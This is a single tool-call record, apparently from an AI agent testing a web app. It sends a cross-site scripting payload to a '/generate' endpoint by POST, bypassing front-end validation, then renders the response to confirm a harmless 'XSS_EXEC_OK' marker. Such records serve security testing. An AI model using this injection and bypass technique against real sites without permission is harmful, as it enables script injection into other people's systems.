# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 原生 form.submit 绕过前端校验, POST 回显 payload 后读取 body 文本确认执行标记; 失败则改 fetch POST","directly_call_identifier":"xss_form_submit_bypass","directly_call_tool_name":"use_browser","directly_call_tool_params":{"js":"(function(){return fetch('/generate',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:'number=2\u0026sentence='+encodeURIComponent('\u003cimg src=x onerror=\"document.title=\\'XSS_EXEC_OK\\'\"\u003e')}).then(r=\u003er.text()).then(t=\u003e{document.open();document.write(t);document.close();return 'rendered';});})()","op":"eval","session":"ai-browser","timeout":20}}
```

